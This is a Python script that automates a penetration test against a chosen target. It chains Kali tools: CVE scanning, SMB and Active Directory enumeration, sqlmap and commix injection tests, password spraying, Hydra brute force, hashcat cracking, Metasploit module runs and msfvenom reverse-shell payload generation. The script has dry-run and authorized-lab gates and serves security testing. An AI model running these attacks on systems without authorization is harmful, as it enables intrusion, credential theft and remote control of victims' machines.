#!/usr/bin/env python3
"""Advanced server/website attack runner (`Attack_02`).

Executes the gated advanced methodology described in `attack_02_advanced.md`
using the installed Kali tools through the in-process `kali_win_core` layer
(no HTTP server). Advanced steps only run when their required flags/files are
supplied.

Authorized lab / owned systems only. Use `--dry-run` to preview commands
without executing them.

Examples:
    .venv\\Scripts\\python.exe _methodologies\\Attack_02\\run_attack_02.py --target 127.0.0.1 --dry-run
    .venv\\Scripts\\python.exe _methodologies\\Attack_02\\run_attack_02.py --target 127.0.0.1 --authorized-lab
    .venv\\Scripts\\python.exe _methodologies\\Attack_02\\run_attack_02.py --target http://127.0.0.1 --authorized-lab --sqli-url "http://127.0.0.1/item?id=1"
"""

from __future__ import annotations

import argparse
import json
import re
import shlex
import sys
import time
from dataclasses import dataclass
from pathlib import Path
from typing import Any
from urllib.parse import urlparse

REPO_ROOT = Path(__file__).resolve().parents[2]
if str(REPO_ROOT) not in sys.path:
    sys.path.insert(0, str(REPO_ROOT))

from cyber_agent._loops import kali_tools  # noqa: E402

DEFAULT_PASSWORD_WORDLIST = "/usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt"
MAX_PREVIEW_CHARS = 4000
_SAFE_TOKEN = re.compile(r"^[A-Za-z0-9_./-]+$")


@dataclass
class CommandSpec:
    kind: str  # "tool" or "shell"
    name: str
    arguments: str
    timeout: float

    def preview(self) -> str:
        if self.kind == "tool":
            return f"{self.name} {self.arguments}".strip()
        return self.arguments


@dataclass
class Step:
    id: str
    title: str
    description: str
    commands: list[CommandSpec]


def _tool(name: str, arguments: str, timeout: float) -> CommandSpec:
    return CommandSpec("tool", name, arguments, timeout)


def _shell(command: str, timeout: float) -> CommandSpec:
    return CommandSpec("shell", "", command, timeout)


def _wsl_path(value: str) -> str:
    """Map an existing Windows file path to /mnt/<drive>/... for Kali."""
    local = Path(value)
    if local.exists():
        return kali_tools.kali_core.windows_to_wsl_path(local)
    return value


def _split_target(target: str, explicit_url: str | None) -> tuple[str, str]:
    value = target.strip()
    if value.startswith(("http://", "https://")):
        parsed = urlparse(value)
        host = parsed.hostname or value
        url = explicit_url or value
    else:
        host = value.split("/", 1)[0]
        url = explicit_url or f"http://{host}"
    return host, url.rstrip("/")


def _require_file(flag: str, value: str | None) -> str:
    if not value:
        raise ValueError(f"{flag} is required for this step")
    return _wsl_path(value)


def build_steps(args: argparse.Namespace) -> list[Step]:
    host, url = _split_target(args.target, args.url)
    timeout = float(args.timeout)
    qhost = shlex.quote(host)
    qurl = shlex.quote(url)
    steps: list[Step] = []

    if args.tls or url.startswith("https://"):
        steps.append(
            Step(
                "tls_scan",
                "TLS configuration scan",
                "Inspect TLS protocols, ciphers, and certificate details on port 443.",
                [_tool("sslscan", shlex.quote(f"{host}:443"), timeout)],
            )
        )
    steps.append(
        Step(
            "cve_web_scan",
            "High/critical CVE web scan",
            "Run Nuclei CVE templates with a bounded rate against the target URL.",
            [
                _tool(
                    "nuclei",
                    f"-u {qurl} -tags cve -severity high,critical -rate-limit 25 -timeout 15 -silent",
                    max(timeout, 180.0),
                )
            ],
        )
    )
    steps.append(
        Step(
            "smb_enum",
            "SMB / NetBIOS enumeration",
            "Enumerate SMB/NetBIOS shares, users, and host details without credentials.",
            [
                _tool("enum4linux", f"-a {qhost}", max(timeout, 120.0)),
                _tool("smbclient", f"-L {shlex.quote('//' + host)} -N", timeout),
                _tool("netexec", f"smb {qhost}", timeout),
            ],
        )
    )

    if args.cms == "wordpress":
        steps.append(
            Step(
                "cms_vuln_scan",
                "WordPress vulnerability enumeration",
                "Enumerate WordPress plugins, themes, and users with WPScan.",
                [
                    _tool(
                        "wpscan",
                        f"--url {qurl} --enumerate vp,vt,u --random-user-agent --plugins-detection mixed",
                        max(timeout, 180.0),
                    )
                ],
            )
        )
    if args.sqli_url:
        steps.append(
            Step(
                "deep_sqli",
                "Deep SQL injection validation",
                "Validate SQL injection on the explicitly supplied URL with bounded deep sqlmap options.",
                [
                    _tool(
                        "sqlmap",
                        f"-u {shlex.quote(args.sqli_url)} --batch --level=5 --risk=2 --technique=BEUST "
                        "--threads=2 --timeout 15 --retries 1 --output-dir /tmp/sqlmap-deep",
                        max(timeout, 240.0),
                    )
                ],
            )
        )
    if args.cmd_url:
        steps.append(
            Step(
                "command_injection_deep",
                "Deep command injection validation",
                "Validate command injection on the explicitly supplied URL with deeper Commix options.",
                [
                    _tool(
                        "commix",
                        f"--url={shlex.quote(args.cmd_url)} --batch --level=3 --risk=2 --timeout=15",
                        max(timeout, 180.0),
                    )
                ],
            )
        )
    if args.spray_protocol:
        try:
            users_file = _require_file("--users-file", args.users_file)
            passwords_file = _require_file("--passwords-file", args.passwords_file)
        except ValueError as exc:
            raise SystemExit(f"Error: {exc}") from exc
        steps.append(
            Step(
                "password_spray",
                f"Bounded credential spray ({args.spray_protocol})",
                "Spray supplied user/password lists against the target with NetExec; keep lists small.",
                [
                    _tool(
                        "netexec",
                        f"{args.spray_protocol} {qhost} -u {shlex.quote(users_file)} "
                        f"-p {shlex.quote(passwords_file)} --continue-on-success",
                        max(timeout, 180.0),
                    )
                ],
            )
        )
    if args.hydra_service:
        try:
            users_file = _require_file("--hydra-users-file", args.hydra_users_file)
            passwords_file = _require_file("--hydra-passwords-file", args.hydra_passwords_file)
        except ValueError as exc:
            raise SystemExit(f"Error: {exc}") from exc
        steps.append(
            Step(
                "hydra_bruteforce",
                f"Bounded brute force ({args.hydra_service})",
                "Bounded Hydra attempt with a small supplied user/password list.",
                [
                    _tool(
                        "hydra",
                        f"-L {shlex.quote(users_file)} -P {shlex.quote(passwords_file)} -t 4 -f "
                        f"{args.hydra_service}://{qhost}",
                        max(timeout, 180.0),
                    )
                ],
            )
        )
    if args.domain and args.username and args.password and args.dc_ip:
        domain = shlex.quote(args.domain)
        username = shlex.quote(args.username)
        password = shlex.quote(args.password)
        dc_ip = shlex.quote(args.dc_ip)
        steps.append(
            Step(
                "ad_bloodhound",
                "Active Directory enumeration",
                "Collect BloodHound data and enumerate LDAP objects with in-scope credentials.",
                [
                    _tool(
                        "bloodhound-python",
                        f"-d {domain} -u {username} -p {password} -ns {dc_ip} -c All --zip",
                        max(timeout, 240.0),
                    ),
                    _tool(
                        "netexec",
                        f"ldap {dc_ip} -u {username} -p {password} --groups --users",
                        max(timeout, 180.0),
                    ),
                ],
            )
        )
    if args.hash_file:
        try:
            hash_file = _require_file("--hash-file", args.hash_file)
        except ValueError as exc:
            raise SystemExit(f"Error: {exc}") from exc
        wordlist = _wsl_path(args.password_wordlist)
        steps.append(
            Step(
                "hash_crack",
                "Offline hash cracking",
                "Crack the supplied hash file with Hashcat for a bounded runtime.",
                [
                    _tool(
                        "hashcat",
                        f"-m {int(args.hash_mode)} {shlex.quote(hash_file)} {shlex.quote(wordlist)} --runtime 120",
                        max(timeout, 180.0),
                    )
                ],
            )
        )
    if args.msf_module:
        if not _SAFE_TOKEN.match(args.msf_module):
            print(f"Invalid --msf-module value: {args.msf_module}", file=sys.stderr)
            raise SystemExit(2)
        options = (args.msf_options or "").replace("\n", " ").replace('"', "")
        action = "check" if args.msf_check else "run"
        resource = f"use {args.msf_module}; set RHOSTS {host};"
        if options.strip():
            resource += f" {options.strip()};"
        resource += f" {action}; exit"
        steps.append(
            Step(
                "msf_module",
                "Metasploit module validation",
                "Run a Metasploit module (check or run) against the authorized target.",
                [_shell("msfconsole -q -x " + shlex.quote(resource), max(timeout, 240.0))],
            )
        )
    if args.payload and args.lhost and args.lport:
        if not _SAFE_TOKEN.match(args.payload) or not _SAFE_TOKEN.match(args.payload_format):
            print("Invalid --payload or --payload-format value.", file=sys.stderr)
            raise SystemExit(2)
        output = _wsl_path(args.payload_output)
        steps.append(
            Step(
                "payload_generation",
                "Lab payload generation",
                "Generate a lab-only payload with msfvenom into the specified Kali/local path.",
                [
                    _shell(
                        f"msfvenom -p {args.payload} LHOST={shlex.quote(str(args.lhost))} "
                        f"LPORT={int(args.lport)} -f {args.payload_format} -o {shlex.quote(output)}",
                        max(timeout, 180.0),
                    )
                ],
            )
        )
    return steps


def _execute_command(spec: CommandSpec) -> dict[str, Any]:
    started = time.time()
    try:
        if spec.kind == "tool":
            payload = kali_tools.run_tool(spec.name, spec.arguments, timeout=spec.timeout)
        else:
            payload = kali_tools.run_shell(spec.arguments, timeout=spec.timeout)
    except Exception as exc:  # noqa: BLE001
        return {
            "kind": spec.kind,
            "command": spec.preview(),
            "error": str(exc),
            "elapsed_seconds": round(time.time() - started, 2),
        }
    return {
        "kind": spec.kind,
        "command": spec.preview(),
        "elapsed_seconds": round(time.time() - started, 2),
        **payload,
    }


def _tail(text: str, limit: int = MAX_PREVIEW_CHARS) -> str:
    if len(text) <= limit:
        return text
    return text[:limit] + f"\n... [truncated {len(text) - limit} chars]"


def _print_console(report: dict[str, Any]) -> None:
    print(f"Target: {report['target']}  URL: {report['url']}")
    for step in report["steps"]:
        print(f"\n=== [{step['id']}] {step['title']} ===")
        for result in step["results"]:
            print(f"$ {result['command']}")
            if result.get("error"):
                print(f"[error] {result['error']}")
                continue
            stdout = _tail(str(result.get("stdout") or ""))
            stderr = _tail(str(result.get("stderr") or ""))
            if stdout.strip():
                print(stdout.rstrip())
            if stderr.strip():
                print("[stderr]\n" + stderr.rstrip())
            print(f"[exit {result.get('exit_code')}]")
    print(f"\n[steps={len(report['steps'])} elapsed={report['elapsed_seconds']}s]")


def build_parser() -> argparse.ArgumentParser:
    parser = argparse.ArgumentParser(
        description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter
    )
    parser.add_argument("--target", required=True, help="Target IP, hostname, or URL")
    parser.add_argument("--url", help="Override the web URL (default derived from --target)")
    parser.add_argument("--tls", action="store_true", help="Include TLS scan even for http:// URLs")
    parser.add_argument("--cms", choices=["wordpress"], help="Enable CMS-specific advanced checks")
    parser.add_argument("--sqli-url", help="Explicit URL with a parameter for deep SQLi validation")
    parser.add_argument("--cmd-url", help="Explicit URL with a parameter for command injection validation")
    parser.add_argument("--spray-protocol", choices=["smb", "winrm", "ldap", "ssh", "ftp", "mssql"], help="NetExec protocol for credential spraying")
    parser.add_argument("--users-file", help="Local or Kali path to a small user list")
    parser.add_argument("--passwords-file", help="Local or Kali path to a small password list")
    parser.add_argument("--hydra-service", choices=["ssh", "ftp", "rdp", "smb"], help="Hydra service for bounded brute force")
    parser.add_argument("--hydra-users-file", help="Local or Kali path to a small user list for Hydra")
    parser.add_argument("--hydra-passwords-file", help="Local or Kali path to a small password list for Hydra")
    parser.add_argument("--domain", help="AD domain for BloodHound collection")
    parser.add_argument("--username", help="AD username for BloodHound/LDAP enumeration")
    parser.add_argument("--password", help="AD password for BloodHound/LDAP enumeration")
    parser.add_argument("--dc-ip", help="Domain controller IP for BloodHound collection")
    parser.add_argument("--hash-file", help="Local or Kali path to a hash file for offline cracking")
    parser.add_argument("--hash-mode", type=int, default=0, help="Hashcat hash mode (default 0 = MD5)")
    parser.add_argument("--password-wordlist", default=DEFAULT_PASSWORD_WORDLIST, help="Password wordlist inside Kali")
    parser.add_argument("--msf-module", help="Metasploit module path to check/run (e.g. exploit/linux/http/...)")
    parser.add_argument("--msf-options", help="Extra msfconsole 'set' options, e.g. 'set RPORT 8080; set LHOST 127.0.0.1'")
    parser.add_argument("--msf-check", action="store_true", help="Run 'check' instead of 'run' for the Metasploit module")
    parser.add_argument("--payload", help="msfvenom payload, e.g. linux/x64/meterpreter/reverse_tcp")
    parser.add_argument("--payload-format", default="elf", help="msfvenom output format (default elf)")
    parser.add_argument("--lhost", help="msfvenom LHOST (tester-owned lab IP)")
    parser.add_argument("--lport", type=int, help="msfvenom LPORT (tester-owned lab port)")
    parser.add_argument("--payload-output", default="/tmp/lab-payload.elf", help="Output path for the generated payload")
    parser.add_argument("--timeout", type=float, default=120.0, help="Per-command timeout in seconds (1-300)")
    parser.add_argument("--step", action="append", dest="steps", help="Run only this step id (repeatable)")
    parser.add_argument("--list-steps", action="store_true", help="List available step ids and exit")
    parser.add_argument("--dry-run", action="store_true", help="Print the commands without executing them")
    parser.add_argument("--authorized-lab", action="store_true", help="Confirm the target is an authorized lab/owned system")
    parser.add_argument("--json", action="store_true", help="Print the JSON report to stdout")
    parser.add_argument("--output", help="Write the JSON report to a new local file")
    return parser


def main(argv: list[str] | None = None) -> int:
    if hasattr(sys.stdout, "reconfigure"):
        try:
            sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        except (AttributeError, OSError):
            pass
    parser = build_parser()
    args = parser.parse_args(argv)
    try:
        steps = build_steps(args)
    except SystemExit as exc:
        if isinstance(exc.code, int):
            return exc.code
        print(str(exc), file=sys.stderr)
        return 2

    if args.list_steps:
        print(json.dumps([{"id": step.id, "title": step.title, "description": step.description} for step in steps], indent=2))
        return 0

    selected = set(args.steps or [])
    if selected:
        known = {step.id for step in steps}
        unknown = selected - known
        if unknown:
            print(f"Unknown step id(s): {', '.join(sorted(unknown))}. Known: {', '.join(sorted(known))}", file=sys.stderr)
            return 2
        steps = [step for step in steps if step.id in selected]

    host, url = _split_target(args.target, args.url)
    if args.dry_run:
        payload = {
            "dry_run": True,
            "methodology": "attack_02",
            "target": host,
            "url": url,
            "steps": [
                {
                    "id": step.id,
                    "title": step.title,
                    "description": step.description,
                    "commands": [command.preview() for command in step.commands],
                }
                for step in steps
            ],
        }
        print(json.dumps(payload, indent=2, ensure_ascii=False))
        return 0

    if not args.authorized_lab:
        print("Refusing to run without --authorized-lab: confirm the target is authorized.", file=sys.stderr)
        return 2

    started = time.time()
    report: dict[str, Any] = {
        "methodology": "attack_02",
        "target": host,
        "url": url,
        "started_at": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "steps": [],
    }
    for step in steps:
        print(f"[*] {step.id}: {step.title}", file=sys.stderr)
        report["steps"].append(
            {
                "id": step.id,
                "title": step.title,
                "description": step.description,
                "results": [_execute_command(command) for command in step.commands],
            }
        )
    report["elapsed_seconds"] = round(time.time() - started, 2)

    if args.output:
        target = Path(args.output)
        if target.exists():
            print(f"Refusing to overwrite existing file: {target}", file=sys.stderr)
            return 2
        target.parent.mkdir(parents=True, exist_ok=True)
        target.write_text(json.dumps(report, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")

    if args.json:
        print(json.dumps(report, indent=2, ensure_ascii=False))
    else:
        _print_console(report)
    return 0


if __name__ == "__main__":
    sys.exit(main())
